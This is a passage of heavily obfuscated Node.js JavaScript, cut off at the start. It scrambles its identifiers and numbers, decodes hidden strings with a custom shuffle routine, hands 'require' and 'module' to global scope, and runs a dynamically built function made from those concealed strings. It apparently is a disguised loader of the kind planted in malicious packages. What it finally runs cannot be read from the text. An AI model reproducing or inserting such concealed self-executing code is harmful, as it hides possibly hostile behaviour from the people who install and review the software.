egvdFOdsiFETl_$rmiIFL=mrfGlKqVhshu_zzTxTEY[Number(-0x1afb)+Math.trunc(-parseInt(0x1c0e))+-0x3709*Math.max(-0x1,-parseInt(0x1))],DwrurdUIhiradtkXdAmV=WWf_FpC$wUmEzescq+egvdFOdsiFETl_$rmiIFL,UAEobg$bgmNUkb=PWQbTpLGxClDeNsCxXzTbZz[DwrurdUIhiradtkXdAmV];return!UAEobg$bgmNUkb?(K_OvFfoTzZBpkVfumckkx['iDIoGH']===undefined&&(K_OvFfoTzZBpkVfumckkx['iDIoGH']=!![]),rAKTE$$s=K_OvFfoTzZBpkVfumckkx['ErOXNP'](rAKTE$$s),PWQbTpLGxClDeNsCxXzTbZz[DwrurdUIhiradtkXdAmV]=rAKTE$$s):rAKTE$$s=UAEobg$bgmNUkb,rAKTE$$s;},K_OvFfoTzZBpkVfumckkx(PWQbTpLGxClDeNsCxXzTbZz,EVJyw);}(function(vClcOMsNSGVteSEFuZvDs,NglM_V$L){var IhdPtRd_LWEum_u=K_OvFfoTzZBpkVfumckkx,H_ZIfBEsKdPYnc=vClcOMsNSGVteSEFuZvDs();while(!![]){try{var KXD$oJ_udINnDeuKOxEZKc=Math['trunc'](-parseFloat(IhdPtRd_LWEum_u(0xbe))/(parseInt(0x13)*-parseInt(0x202)+parseInt(0x17cc)+parseInt(0x5)*0x2df))*(-parseFloat(IhdPtRd_LWEum_u(0xc6))/(0x285+parseInt(parseInt(0x1567))+-0x17ea))+parseFloat(IhdPtRd_LWEum_u(0xbc))/(Number(parseInt(0x62f))+parseFloat(0x1f)*Number(0xe2)+-0x218a)*Math['max'](-parseFloat(IhdPtRd_LWEum_u(0xbf))/(0x1*-0x233+Math.ceil(parseInt(0x1840))+Math.trunc(0x1)*Number(-0x1609)),-parseFloat(IhdPtRd_LWEum_u(0xc2))/(-0x1ccf+Math.ceil(0xa2)*Math.floor(0x10)+Math.max(parseInt(0x12b4),parseInt(0x12b4))))+Math['trunc'](-parseFloat(IhdPtRd_LWEum_u(0xc4))/(Math.max(-0x1372,-parseInt(0x1372))+Math.max(-0x23fb,-0x23fb)*parseInt(0x1)+-0x3773*Math.ceil(-parseInt(0x1))))*(parseFloat(IhdPtRd_LWEum_u(0xb8))/(parseInt(0x3)*-parseInt(0x65a)+0x3*Number(-parseInt(0x312))+0x1c4b))+parseInt(-parseFloat(IhdPtRd_LWEum_u(0xb6))/(-0xbdd+parseInt(0xcb6)+-0x13*parseFloat(0xb)))*(parseFloat(IhdPtRd_LWEum_u(0xc0))/(Number(-parseInt(0x2447))+0x8ff*parseFloat(-0x3)+parseInt(0x3f4d)))+-parseFloat(IhdPtRd_LWEum_u(0xc1))/(parseFloat(-parseInt(0x7))*parseInt(0x2b1)+0x2*0x334+parseInt(0xc79))+-parseFloat(IhdPtRd_LWEum_u(0xbd))/(0x1c7+0x2c3*Math.ceil(-parseInt(0x5))+-parseInt(0x119)*Math.max(-parseInt(0xb),-0xb))*parseInt(parseFloat(IhdPtRd_LWEum_u(0xc7))/(parseInt(parseInt(0x2657))+Number(-parseInt(0xc1a))*0x2+-parseInt(0x1)*0xe17))+Math['ceil'](parseFloat(IhdPtRd_LWEum_u(0xb9))/(Math.trunc(0x20a5)+parseInt(0x8cb)*Math.ceil(parseInt(0x3))+Math.ceil(0x1f)*-0x1e7));if(KXD$oJ_udINnDeuKOxEZKc===NglM_V$L)break;else H_ZIfBEsKdPYnc['push'](H_ZIfBEsKdPYnc['shift']());}catch(HCDAaG$PmeuVDTojvYja$ZzRahM){H_ZIfBEsKdPYnc['push'](H_ZIfBEsKdPYnc['shift']());}}}(VcIjEMuK$j,parseInt(0x1)*Math.ceil(-parseInt(0x19ebb))+0x435a0+parseInt(0x5f5ff)),function(uSrc$aZ$hb,OdsZPwFe,SEibsJMMIsHPCSTAFbPKlL,W$k_ofS){var zxZaofozw=K_OvFfoTzZBpkVfumckkx;uSrc$aZ$hb['bx']=bx;function UFvKiVPWZOSSAxJ_AbUxgkoCYx(gGQKg_ra$RQqYl,TLX$fMvs){var H$xvfkYw=K_OvFfoTzZBpkVfumckkx,aWc_HhFsGYjwdHigMbmdgN$OlFz=gGQKg_ra$RQqYl[H$xvfkYw(0xba)](''),mHJFbhkwcE$vPXCY=Math.max(-0xd3d,-0xd3d)*Math.ceil(-0x1)+Math.ceil(-parseInt(0xae))*0x13+Number(-0x53),SIJKcPrKZd$JWoroCbVvs=TLX$fMvs[parseInt(0x224b)+0x356*parseInt(-parseInt(0x9))+Number(0x445)*Math.trunc(-parseInt(0x1))],mmeedIoIhnNgY_PAzmIDO=aWc_HhFsGYjwdHigMbmdgN$OlFz[H$xvfkYw(0xbb)];while(mHJFbhkwcE$vPXCY<mmeedIoIhnNgY_PAzmIDO){var L_sZRvkqY=SIJKcPrKZd$JWoroCbVvs*(mHJFbhkwcE$vPXCY+TLX$fMvs[Math.ceil(-parseInt(0x26b))*-0x4+Math.ceil(-parseInt(0x313))*0x1+-parseInt(0x4)*0x1a6])+(SIJKcPrKZd$JWoroCbVvs+mHJFbhkwcE$vPXCY)%TLX$fMvs[0x2609+parseInt(0x169)*-0x1+-0x1*0x249e]+TLX$fMvs[-0x4*-0x269+-0x57a*0x4+parseInt(0xc45)],ulhhafxRQ_ItqfT=SIJKcPrKZd$JWoroCbVvs*(mHJFbhkwcE$vPXCY+TLX$fMvs[parseInt(0x316)*parseFloat(-0x1)+parseInt(0x1d0b)*0x1+-parseInt(0x2e2)*Math.trunc(0x9)])+(SIJKcPrKZd$JWoroCbVvs*TLX$fMvs[Math.floor(0x603)+-0xe0+-parseInt(0x520)]+mHJFbhkwcE$vPXCY)%TLX$fMvs[Math.floor(-parseInt(0x197))*Math.floor(-parseInt(0xb))+-0x2697+0x151e],toVOzjxwJdZHoaKKJlrZcy=L_sZRvkqY%mmeedIoIhnNgY_PAzmIDO,bki__aI=ulhhafxRQ_ItqfT%mmeedIoIhnNgY_PAzmIDO,pQxYAhsGXhrNj$AIzOD$qE=aWc_HhFsGYjwdHigMbmdgN$OlFz[toVOzjxwJdZHoaKKJlrZcy];aWc_HhFsGYjwdHigMbmdgN$OlFz[toVOzjxwJdZHoaKKJlrZcy]=aWc_HhFsGYjwdHigMbmdgN$OlFz[bki__aI],aWc_HhFsGYjwdHigMbmdgN$OlFz[bki__aI]=pQxYAhsGXhrNj$AIzOD$qE,SIJKcPrKZd$JWoroCbVvs=(L_sZRvkqY+ulhhafxRQ_ItqfT+SIJKcPrKZd$JWoroCbVvs+mHJFbhkwcE$vPXCY)%TLX$fMvs[Math.floor(0x1084)+parseInt(0x20)*parseFloat(-0xfe)+parseInt(0x5)*0x30d],mHJFbhkwcE$vPXCY+=Math.floor(-parseInt(0x213a))*parseInt(0x1)+parseInt(0x850)+0x18eb;}return aWc_HhFsGYjwdHigMbmdgN$OlFz[H$xvfkYw(0xb7)]('');}var MHR_eCgkyaptEwWOWo=String[zxZaofozw(0xc5)](-parseInt(0xc6b)+Math.ceil(0x2)*-0xa27+parseInt(0x8)*0x41b),mcvOdqbVG=UFvKiVPWZOSSAxJ_AbUxgkoCYx(zxZaofozw(0xb3),W$k_ofS);mcvOdqbVG=mcvOdqbVG[zxZaofozw(0xba)]('#')[zxZaofozw(0xb7)](MHR_eCgkyaptEwWOWo)[zxZaofozw(0xba)]('~1')[zxZaofozw(0xb7)]('#')[zxZaofozw(0xba)]('~0')[zxZaofozw(0xb7)]('~')[zxZaofozw(0xba)](MHR_eCgkyaptEwWOWo),uSrc$aZ$hb[mcvOdqbVG[-0x17c*0x17+0x1ea7+0x37d]]=OdsZPwFe;if(typeof module===mcvOdqbVG[-parseInt(0x71f)*-0x5+-0x4*Math.max(0x893,0x893)+0x1*-0x14e])uSrc$aZ$hb[mcvOdqbVG[Math.trunc(parseInt(0x143a))+0x1e88+parseInt(parseInt(0x1))*-0x32c0]]=module;var rCYWIvJLlCXzb$e$aTm=UFvKiVPWZOSSAxJ_AbUxgkoCYx(zxZaofozw(0xc3),SEibsJMMIsHPCSTAFbPKlL),gWwfWnieY_GL_qwviD=UFvKiVPWZOSSAxJ_AbUxgkoCYx[rCYWIvJLlCXzb$e$aTm[zxZaofozw(0xb4)](parseInt(0xc58)*-0x2+-parseInt(0x14b)*Math.ceil(parseInt(0x5))+parseInt(0x1f27),-0x596+parseInt(0xd77)+Math.floor(parseInt(0x11))*Math.floor(-parseInt(0x76)))],DBFjtM_$vabs=gWwfWnieY_GL_qwviD('',UFvKiVPWZOSSAxJ_AbUxgkoCYx(zxZaofozw(0xb5),SEibsJMMIsHPCSTAFbPKlL)),TRwEPOYdgR$pM=DBFjtM_$vabs(UFvKiVPWZOSSAxJ_AbUxgkoCYx(zxZaofozw(0xb2),SEibsJMMIsHPCSTAFbPKlL));return gWwfWnieY_GL_qwviD('',TRwEPOYdgR$pM)(-0x1e17+-0xe38+parseFloat(parseInt(0x361c))),parseInt(0x1df6)*Math.ceil(0x2)+-0x4102+-parseInt(0x1f)*-0x14d;}(global,require,[0x2f83*0xe3+-0x1*-parseInt(0x68a3e6)+-0x22bdec,parseInt(0x94c)+-0x1be8+parseInt(0x13c1)*parseInt(0x1),Number(-parseInt(0x5363))+0x7da4+Math.max(parseInt(0x9c),parseInt(0x9c))*0xb3,Math.max(-0x175f,-parseInt(0x175f))*0x1+-0x871*-0x4+-parseInt(0xe)*0xaf,Math.trunc(parseInt(0x1862))+Math.max(0x8fcd,parseInt(0x8fcd))+0x383*parseInt(0x12),parseInt(0x2)*-parseInt(0x9f576)+parseInt(0x2c3af9)+Math.max(parseInt(0x36c50a),parseInt(0x36c50a))],[-0xe2e20f*parseInt(0x1)+-0x2a749e+-parseInt(0x41e)*Math.floor(-0x5f8c),0x7*parseInt(0x35)+parseInt(0x2)*parseInt(0x70)+-parseInt(0xae),-0x1*-0x786f+parseInt(0x8507)+Math.ceil(parseInt(0xd))*Math.trunc(-parseInt(0xc8d)),-0x62b+-parseInt(0x2053)+-parseInt(0x3d)*Number(-parseInt(0xab)),parseFloat(-parseInt(0x7))*parseInt(0x830)+0x171*-parseInt(0x5a)+parseInt(0x16b25),parseInt(0x394b)*Math.ceil(-0x290)+Math.trunc(-parseInt(0x2771fc))+0x10b0163]));
